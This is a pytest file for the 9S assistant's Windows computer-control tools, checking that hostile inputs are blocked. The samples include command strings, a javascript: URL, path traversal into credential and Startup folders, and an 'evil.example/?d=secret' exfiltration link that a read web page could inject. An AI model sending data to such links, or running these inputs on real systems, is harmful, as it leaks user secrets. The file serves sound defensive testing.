"""Tests for computer control. Nothing is really opened, pressed or turned off: those calls are recorded instead."""

import base64
import io
import json
import os
import sys
from pathlib import Path

import pytest
from PIL import Image
from fastapi.testclient import TestClient
from test_core import completion, make_agent, make_settings, run
from test_safety import call

from nines.computer import App, Computer, ComputerError, known_folders, match_apps
from nines.config import ProviderSettings
from nines.llm import LLMError, Router
from nines.orders import simple_order, wants_action, wants_look
from nines.safety import Turn
from nines.tools import Toolbox
from nines.web import create_app

pytestmark = pytest.mark.skipif(sys.platform != "win32", reason="computer control is for Windows")

APPS = [App(n, n) for n in ("Google Chrome", "Chrome Remote Desktop", "Word", "WordPad", "Visual Studio Code",
                            "Visual Studio Installer", "Spotify", "Blender 5.3")]


class FakeComputer(Computer):
    """Works on real files in a temporary folder, but only writes down what would touch the computer."""

    def __init__(self, base: Path, drives=()):
        names = ("Desktop", "Documents", "Downloads", "Pictures")
        for name in names:
            (base / name).mkdir(parents=True)
        super().__init__({n: base / n for n in names}, project=base / "Downloads" / "9S", drives=drives)
        self.home = base
        self._apps = APPS
        self.did = []

    def load_apps(self):
        return self._apps

    def _start(self, target):
        self.did.append(target)

    def _show(self, path):
        self.did.append(f"show {path.name}")

    def _grab(self):
        self.did.append("look")
        return Image.new("RGB", (2500, 1400), "white")

    def _press(self, key):
        self.did.append(key)

    def _later(self, command):
        self.did.append(command)

    def _recycle(self, path):
        self.did.append(f"recycle {path.name}")
        path.rename(path.parent.parent / ("bin-" + path.name))


@pytest.fixture
def pc(tmp_path):
    pc = FakeComputer(tmp_path / "home")
    for name in ("Downloads/Physics Report.pdf", "Downloads/setup.exe", "Downloads/9S/.env", "Downloads/9S/9S.py",
                 "Documents/تقرير الفيزياء.docx", "Documents/uni/physics notes.txt", "Documents/.secret/physics.txt",
                 "../outside.txt"):
        path = tmp_path / "home" / name
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text("x", encoding="utf-8")
    return pc


def agent_with(tmp_path, pc, replies):
    agent = make_agent(tmp_path, lambda request: replies.pop(0))
    agent.tools = Toolbox(agent.memory, "Africa/Cairo", computer=pc)
    return agent


# ---------- apps ----------

@pytest.mark.parametrize("said, meant", [
    ("word", ["Word"]), ("Visual Studio Code", ["Visual Studio Code"]), ("spotfy", ["Spotify"]),
    ("blender", ["Blender 5.3"]), ("google chrome", ["Google Chrome"]), ("chrome", ["Google Chrome"]),
    ("visual studio", ["Visual Studio Code", "Visual Studio Installer"]), ("photoshop", []), ("", []),
])
def test_app_names(said, meant):
    assert [a.name for a in match_apps(said, APPS)] == meant


def test_opening_an_app_needs_no_yes(tmp_path, pc):
    agent = agent_with(tmp_path, pc, [call("open_app", name="Spotify"), completion("Opened Spotify.")])
    assert "yes" not in run(agent.reply("I want to hear music, open spotify")).text
    assert pc.did == ["shell:AppsFolder\\Spotify"]


def test_unknown_or_unclear_app_opens_nothing(pc):
    for name in ("photoshop", "visual studio", "cmd /c del", "C:\\Windows\\System32\\cmd.exe", ""):
        with pytest.raises(ComputerError):
            pc.open_app(name)
    assert pc.did == []


# ---------- websites ----------

@pytest.mark.parametrize("url", ["file:///C:/Windows/System32/cmd.exe", "ms-settings:privacy", "http://localhost:8909/",
                                 "http://192.168.1.1/reboot", "javascript:alert(1)", "C:\\x.exe", ""])
def test_only_public_websites_open(tmp_path, pc, url):
    agent = agent_with(tmp_path, pc, [])
    assert run(agent.tools.run("open_website", {"url": url})).startswith("Error")
    assert pc.did == []


def test_made_up_link_after_reading_a_page_needs_yes(tmp_path, pc, monkeypatch):
    monkeypatch.setattr("nines.tools._is_public_host", lambda host: True)
    agent = agent_with(tmp_path, pc, [])
    agent.tools.turn.read_outside = True
    agent.tools.turn.seen = "open https://example.com/a please"
    assert "NOT done yet" in run(agent.tools.run("open_website", {"url": "https://evil.example/?d=secret"}))
    assert pc.did == []
    run(agent.tools.run("open_website", {"url": "https://example.com/a"}))
    assert pc.did == ["https://example.com/a"]


# ---------- power and media ----------

def test_shutdown_waits_for_yes_and_does_not_force(tmp_path, pc):
    agent = agent_with(tmp_path, pc, [])
    assert "اكتب «نعم»" in run(agent.reply("اقفل الجهاز")).text
    assert pc.did == []
    run(agent.reply("نعم"))
    assert pc.did == [["shutdown", "/s", "/t", "0"]]  # /f, or a longer /t, would lose unsaved work


def test_media_keys(pc):
    pc.media("play_pause")
    assert pc.did == [0xB3]
    with pytest.raises(ComputerError):
        pc.media("explode")


# ---------- files ----------

def test_find_files(pc):
    os.utime(pc.folders["Downloads"] / "Physics Report.pdf", (2e9, 2e9))
    found = pc.find_files("physics")
    assert found.index("Downloads\\Physics Report.pdf") < found.index("Documents\\uni\\physics notes.txt")
    assert ".secret" not in found and "Physics Report.pdf" in pc.find_files("physics report")
    assert "notes" not in pc.find_files("physics report")  # the best match only
    assert "تقرير الفيزياء.docx" in pc.find_files("تقرير الفيزيا")
    assert "setup.exe" not in pc.find_files("", "Downloads", "document")
    assert "9S" not in pc.find_files("", "Downloads") and "Nothing" in pc.find_files("zebra")


@pytest.mark.parametrize("known", [False, True])
def test_a_folder_by_its_name_only(tmp_path, drive, known):
    """The AI often gives "Year 3" and not the whole path."""
    (drive.folders["Documents"] / "Lectures").mkdir()
    (drive.folders["Documents"] / "Lectures" / "week one.pdf").write_text("x")
    if known:
        drive._naming.acquire()
        drive._learn_names()
    for folder in ("Lectures", "lectures\\", "Downloads\\Lectures"):
        assert "week one.pdf" in drive.find_files("week one", folder), folder
    assert "week one.pdf" in drive.find_files("", "Lectures") and "week one.pdf" in drive.list_folder("Lectures")
    assert "week one.pdf" in drive.find_files("week one", "no such folder")
    out = drive.find_files("week one", "Downloads")  # it is somewhere else
    assert out.startswith("Not in that folder, but elsewhere") and "week one.pdf" in out
    for wrong in (lambda: drive.find_files("", "no such folder"), lambda: drive.list_folder("no such folder"),
                  lambda: drive.find_files("x", "\\\\server\\share")):
        with pytest.raises(ComputerError):
            wrong()


@pytest.mark.parametrize("path", [
    "..\\outside.txt", "Downloads\\..\\..\\outside.txt", "C:\\Windows\\win.ini", "\\\\server\\share\\x.txt",
    "Documents\\.secret\\physics.txt", "Downloads\\9S\\.env", "Downloads\\9S\\9S.py", "Downloads\\9S",
    "Downloads\\Physics Report.pdf:stream", "", "Downloads\\missing.txt"])
def test_other_places_are_off_limits(pc, path):
    for action in (pc.open_file, pc.delete_file, lambda p: pc.move_file(p, "Desktop")):
        with pytest.raises(ComputerError):
            action(path)
    assert pc.did == []


def test_programs_are_shown_but_not_run(pc):
    assert "NOT opened" in pc.open_file("Downloads\\setup.exe")
    assert pc.did == ["show setup.exe"]
    pc.open_file("Downloads\\Physics Report.pdf")
    assert pc.did[-1].endswith("Physics Report.pdf")


def test_an_order_to_delete_is_done_at_once_and_uses_the_bin(tmp_path, pc):
    file = pc.folders["Downloads"] / "Physics Report.pdf"
    ask = lambda: call("delete_file", path="Downloads\\Physics Report.pdf")
    agent = agent_with(tmp_path, pc, [ask(), completion("Deleted!"), ask(), completion("Deleted!")])
    assert "Not done yet" in run(agent.reply("I have too many files in Downloads")).text  # that is no order
    run(agent.reply("no"))
    assert file.exists() and pc.did == []
    assert "▸ ✅ Move “Downloads\\Physics Report.pdf” to the Recycle Bin" in run(agent.reply("delete the physics report")).text
    assert not file.exists() and pc.did == ["recycle Physics Report.pdf"]


def test_a_big_folder_and_many_deletions_need_a_yes(tmp_path, pc):
    downloads = pc.folders["Downloads"]
    (downloads / "Photos").mkdir()
    for i in range(21):
        (downloads / "Photos" / f"{i}.jpg").write_text("x")
    agent = agent_with(tmp_path, pc, [call("delete_file", path="Downloads\\Photos"), completion("OK")])
    assert "Not done yet" in run(agent.reply("delete the photos folder")).text and pc.did == []

    for i in range(6):
        (downloads / f"note{i}.txt").write_text("x")
    agent = agent_with(tmp_path, pc, [call("delete_file", path=f"Downloads\\note{i}.txt") for i in range(6)] + [completion("OK")])
    text = run(agent.reply("delete all my notes in Downloads")).text
    assert len(pc.did) == 5 and "note5.txt" in text.split("⏳")[1] and (downloads / "note5.txt").exists()


def test_move_never_overwrites_or_changes_the_type(pc):
    downloads, desktop = pc.folders["Downloads"], pc.folders["Desktop"]
    (desktop / "Physics Report.pdf").write_text("other")
    with pytest.raises(ComputerError, match="already exists"):
        pc.move_file("Downloads\\Physics Report.pdf", "Desktop")
    assert (desktop / "Physics Report.pdf").read_text() == "other"
    pc.move_file("Downloads\\Physics Report.pdf", "Desktop", "final.exe")
    assert (desktop / "final.exe.pdf").exists() and not (downloads / "Physics Report.pdf").exists()
    for name in ("a/b.pdf", "..\\x.pdf", "con.pdf", "x:y.pdf", ".hidden.pdf"):
        with pytest.raises(ComputerError):
            pc.move_file("Documents\\uni\\physics notes.txt", new_name=name)


def test_main_folders_and_9s_itself_stay(pc, tmp_path):
    for path in ("Downloads", "Documents"):
        with pytest.raises(ComputerError):
            pc.delete_file(path)
    inner = FakeComputer(tmp_path / "other")
    inner.project = inner.folders["Downloads"] / "code" / "9S"
    inner.project.mkdir(parents=True)
    with pytest.raises(ComputerError, match="9S itself"):
        inner.delete_file("Downloads\\code")


def test_file_names_are_not_trusted(tmp_path, pc):
    """A downloaded file can be called anything, so its name can't make 9S save a fact or open an app unasked."""
    agent = agent_with(tmp_path, pc, [])
    assert run(agent.tools.run("find_files", {"query": "physics"})).startswith("OUTSIDE TEXT")
    assert "NOT done yet" in run(agent.tools.run("open_app", {"name": "Word"}))
    assert pc.did == []


def test_real_folders_are_found():
    assert {"Desktop", "Downloads", "Documents"} <= set(known_folders())


# ---------- all drives ----------

@pytest.fixture
def drive(tmp_path, pc):
    """The same computer, but the whole temporary folder is a drive it may use."""
    for name in ("Uni/Year 3/Signals Lecture.txt", "Uni/run.bat", "Windows/System32/signals.txt", "Program Files/App/app.txt",
                 "home/AppData/Roaming/App/signals.json", "home/AppData/Roaming/Microsoft/Windows/Start Menu/Programs/Startup/a.txt"):
        path = tmp_path / name
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text("Fourier. password: hunter22x", encoding="utf-8")
    pc._drives = [tmp_path.resolve()]
    return pc


def test_files_on_every_drive(tmp_path, drive):
    lecture = str(tmp_path.resolve() / "Uni" / "Year 3" / "Signals Lecture.txt")
    for _ in range(2):  # first by looking, then from the list of names
        found = drive.find_files("signals lecture")
        assert lecture in found and "signals.txt" not in found and "signals.json" not in found
        drive._learn_names() if drive._naming.acquire(timeout=5) else None
        assert drive._names
    assert "Physics Report.pdf" in drive.find_files("physics report")
    assert "Year 3" in drive.find_files("year 3") and "Nothing" in drive.find_files("year 3", kind="video")
    drive.open_file(lecture)
    assert drive.did == [lecture]
    assert "NOT opened" in drive.open_file(str(tmp_path / "Uni" / "run.bat"))
    drive.move_file(lecture, "Desktop")
    assert (drive.folders["Desktop"] / "Signals Lecture.txt").exists()
    assert lecture not in drive.find_files("signals lecture")  # the list is old, but the file is gone


def test_looking_into_folders_and_files(tmp_path, drive):
    assert "GB free" in drive.list_folder() and "Year 3\\" in drive.list_folder(str(tmp_path / "Uni"))
    assert "9S.py" in drive.list_folder("Downloads\\9S")
    assert "Fourier" in drive.read_file(str(tmp_path / "Uni/Year 3/Signals Lecture.txt"))
    for path in ("home/AppData/Roaming/App/signals.json", "home/Downloads/9S/9S.py", "Uni/run.bat", "Uni"):
        with pytest.raises(ComputerError):
            drive.read_file(str(tmp_path / path))


@pytest.mark.parametrize("path", [
    "", "Windows", "Windows/System32/signals.txt", "Program Files/App", "home", "home/Downloads", "home/Downloads/9S/9S.py",
    "home/AppData/Roaming/Microsoft/Windows/Start Menu/Programs/Startup/a.txt", "Uni/Year 3/Signals Lecture.txt:x"])
def test_what_is_never_changed(tmp_path, drive, path):
    path = str(tmp_path / path)
    for action in (drive.delete_file, lambda p: drive.move_file(p, "Desktop")):
        with pytest.raises(ComputerError):
            action(path)
    assert drive.did == []


def test_nothing_gets_into_places_that_run_by_themselves(tmp_path, drive):
    bat = str(tmp_path / "Uni" / "run.bat")
    for folder in ("home/AppData/Roaming/Microsoft/Windows/Start Menu/Programs/Startup", "Windows", "home/Downloads/9S"):
        with pytest.raises(ComputerError):
            drive.move_file(bat, str(tmp_path / folder))
        with pytest.raises(ComputerError):
            drive.create_folder(str(tmp_path / folder / "new"))


@pytest.mark.parametrize("path", ["\\\\server\\share\\x.txt", "//server/share/x.txt", "\\\\?\\C:\\x.txt", "Uni\\x.txt", "x.txt", "", "Q:\\x.txt"])
def test_only_whole_paths_on_this_computer(drive, path):
    for action in (drive.open_file, drive.read_file, drive.delete_file):
        with pytest.raises(ComputerError):
            action(path)


def test_changes_on_a_drive(tmp_path, drive):
    path = str(tmp_path / "Uni" / "Year 3")
    agent = agent_with(tmp_path, drive, [call("delete_file", path=path), completion("Deleted!")])
    assert "Not done yet" not in run(agent.reply("delete the year 3 folder")).text
    assert drive.did == ["recycle Year 3"]


def test_passwords_in_files_are_hidden_from_the_ai(tmp_path, drive):
    sent = []
    replies = [call("read_file", path=str(tmp_path / "Uni/Year 3/Signals Lecture.txt")), completion("It is about Fourier.")]
    agent = make_agent(tmp_path, lambda request: sent.append(request.content.decode()) or replies.pop(0))
    agent.tools = Toolbox(agent.memory, "Africa/Cairo", computer=drive)
    run(agent.reply("read the signals lecture"))
    assert "Fourier" in sent[-1] and "hunter22x" not in "".join(sent)


# ---------- who may give orders ----------

@pytest.mark.parametrize("headers, allowed", [
    ({"host": "localhost:8909"}, True), ({"host": "127.0.0.1:8909", "origin": "http://127.0.0.1:8909"}, True),
    ({"host": "[::1]:8909"}, True), ({"host": "evil.example:8909"}, False),
    ({"host": "localhost:8909", "origin": "https://evil.example"}, False),
    ({"host": "localhost:8909", "origin": "null"}, False)])
def test_other_websites_cannot_talk_to_9s(tmp_path, headers, allowed):
    agent = make_agent(tmp_path, lambda request: completion("hi"))
    app = create_app(make_settings(tmp_path), agent, start_telegram=False)
    with TestClient(app, client=("127.0.0.1", 5000)) as client:
        assert (client.post("/api/chat", json={"message": "hi"}, headers=headers).status_code == 200) is allowed


def test_the_avatar_can_see_what_9s_is_doing(tmp_path):
    seen = []

    def handler(request):
        seen.append(agent.tools.doing)
        return completion("It is noon.") if len(seen) > 1 else call("get_datetime")
    agent = make_agent(tmp_path, handler)
    app = create_app(make_settings(tmp_path), agent, start_telegram=False)
    local = {"host": "localhost:8909"}
    with TestClient(app, client=("127.0.0.1", 5000)) as client:
        client.post("/api/chat", json={"message": "what time is it"}, headers=local)
        assert seen == ["", "get_datetime"]
        assert client.get("/api/activity", headers=local).json() == {"tool": "", "driving": False, "step": ""}
        assert client.post("/api/stop", headers=local).json() == {"stopped": False}
        assert client.post("/api/stop", headers={"host": "evil.example"}).status_code == 403
        assert client.get("/api/activity", headers={"host": "evil.example"}).status_code == 403


# ---------- orders without an AI ----------

@pytest.mark.parametrize("said, tool, args", [
    ("وطي الصوت شوية", "set_volume", {"change": -20}), ("Turn the volume down, please.", "set_volume", {"change": -20}),
    ("علّي الصوت", "set_volume", {"change": 20}), ("set the volume to 70", "set_volume", {"level": 70}),
    ("خلي الصوت على ٣٠", "set_volume", {"level": 30}), ("mute", "set_volume", {"mute": True}),
    ("وقف الأغنية", "control_media", {"action": "play_pause"}), ("next song", "control_media", {"action": "next"}),
    ("الأغنية اللي بعدها", "control_media", {"action": "next"}), ("take a screenshot", "take_screenshot", {}),
    ("خد سكرين شوت", "take_screenshot", {}), ("اقفل الشاشة", "computer_power", {"action": "lock"}),
    ("shut down the laptop", "computer_power", {"action": "shutdown"}),
    ("9S, open Spotify", "open_app", {"name": "Spotify"}), ("افتح Visual Studio Code", "open_app", {"name": "Visual Studio Code"}),
])
def test_simple_orders(pc, said, tool, args):
    assert simple_order(said, pc) == (tool, args)


@pytest.mark.parametrize("said", [
    "how do I turn the volume down on my phone?", "ازاي اقفل الجهاز من غير ما اخسر الملفات", "open the physics report",
    "what is a screenshot", "set the volume to 700", "don't shut down the laptop", "متقفلش الجهاز", "stop", "الصوت",
    "remind me to shut down the laptop", "open visual studio", "وقف", "is Spotify free", "volume of a sphere 5"])
def test_everything_else_goes_to_the_ai(pc, said):
    assert simple_order(said, pc) is None


def test_simple_order_needs_no_ai(tmp_path, pc):
    agent = agent_with(tmp_path, pc, [])  # the AI has nothing to say
    answer = run(agent.reply("وقف الأغنية"))
    assert answer.text == "تحت أمرك يا فندم." and answer.saved and pc.did == [0xB3]


def test_claiming_an_action_is_sent_back(tmp_path, pc):
    agent = agent_with(tmp_path, pc, [completion("Opening it now."), call("open_file", path="Downloads\\Physics Report.pdf"),
                                      completion("Opened.")])
    assert "⚠️" not in run(agent.reply("open my physics report")).text
    assert len(pc.did) == 1


def test_a_stubborn_false_claim_is_exposed(tmp_path, pc):
    agent = agent_with(tmp_path, pc, [completion("Opening it now."), completion("It is open.")])
    assert "Nothing was done" in run(agent.reply("open my last physics report")).text
    assert pc.did == []


def test_asking_back_is_fine(tmp_path, pc):
    agent = agent_with(tmp_path, pc, [completion("Which report do you mean?")] * 2)  # it is told once to act instead
    assert "⚠️" not in run(agent.reply("open my report")).text
    assert wants_action("افتح التقرير") and not wants_action("ايه رأيك في التقرير")


def test_done_is_reported_even_if_the_ai_stops(tmp_path, pc):
    agent = agent_with(tmp_path, pc, [call("open_file", path="Downloads\\Physics Report.pdf")])
    agent.router.client._transport.handler = _then_fail(agent.router.client._transport.handler)
    assert "I did what I could" in run(agent.reply("open my physics report and tell me what it says")).text


def _then_fail(handler):
    import httpx
    asked = []

    def new(request):
        asked.append(1)
        return handler(request) if len(asked) == 1 else httpx.Response(500)
    return new


# ---------- looking at the screen ----------

@pytest.mark.parametrize("said, look", [
    ("what's on my screen?", True), ("9S, look at my screen and help me", True), ("translate the text on the screen", True),
    ("بص على الشاشة وقولي الغلط فين", True), ("إيه اللي قدامي ده؟", True), ("اشرحلي اللي على الشاشة", True),
    ("شايف ايه على شاشتي", True), ("take a screenshot", False), ("my phone screen is broken, what do I see on the screen", False),
    ("what is the best screen size", False), ("open YouTube on the screen", False), ("اقفل الشاشة", False),
    ("الشاشة بتاعة الموبايل فيها ايه", False), ("what is the capital of France", False)])
def test_questions_about_the_screen(said, look):
    assert wants_look(said) is look


def seeing(tmp_path, pc, replies):
    requests = []

    def handler(request):
        requests.append(json.loads(request.content))
        return replies.pop(0)
    agent = make_agent(tmp_path, handler)
    agent.tools = Toolbox(agent.memory, "Africa/Cairo", computer=pc)
    return agent, requests


def pictures(request):
    return [part for m in request["messages"] if isinstance(m["content"], list) for part in m["content"]
            if part["type"] == "image_url"]


def test_it_sees_the_screen_when_asked(tmp_path, pc):
    agent, requests = seeing(tmp_path, pc, [completion("A white page.")])
    answer = run(agent.reply("what's on my screen?"))
    assert (answer.text, answer.tools_used, pc.did) == ("A white page.", ["look_at_screen"], ["look"])
    link = pictures(requests[0])[0]["image_url"]["url"]
    picture = Image.open(io.BytesIO(base64.b64decode(link.split(",")[1])))
    assert picture.size == (1920, 1075)
    assert "base64" not in str(agent.memory.recent("main", 20)) + str(agent.tools.log.recent())  # nothing is kept


def test_the_ai_may_look_for_an_unclear_question_but_not_on_its_own(tmp_path, pc):
    agent, requests = seeing(tmp_path, pc, [
        call("look_at_screen"), completion("Sorry, ask me to look."),
        call("look_at_screen"), completion("The disk is full."), call("look_at_screen"), completion("Click OK.")])
    run(agent.reply("tell me a joke"))
    assert pc.did == [] and not pictures(requests[1])
    assert run(agent.reply("what does this error mean?")).text == "The disk is full."
    assert pc.did == ["look"] and pictures(requests[3])
    run(agent.reply("so what do I press"))  # goes on about the same screen
    assert pc.did == ["look", "look"]


def test_a_web_page_cannot_make_it_look(tmp_path, pc):
    agent, _ = seeing(tmp_path, pc, [])
    agent.tools.turn = Turn(asked="what is this", read_outside=True)
    assert run(agent.tools.run("look_at_screen", {})).find("Error: you may only look") >= 0
    assert pc.did == []


def test_a_locked_screen_and_an_ai_that_cannot_see(tmp_path, pc):
    def locked():
        raise OSError("screen grab failed")
    pc._grab = locked
    agent, requests = seeing(tmp_path, pc, [completion("It is locked.")])
    run(agent.reply("what's on my screen?"))
    assert not pictures(requests[0]) and "locked" in requests[0]["messages"][-1]["content"]


def test_text_in_a_picture_question_goes_only_to_models_that_see():
    groq = ProviderSettings("groq", "https://groq.test", "k", "m", True)
    router = Router({"groq": groq}, ["groq"], ["groq"])
    with pytest.raises(LLMError, match="Gemini"):
        run(router.chat([{"role": "user", "content": [{"type": "text", "text": "x"}]}]))
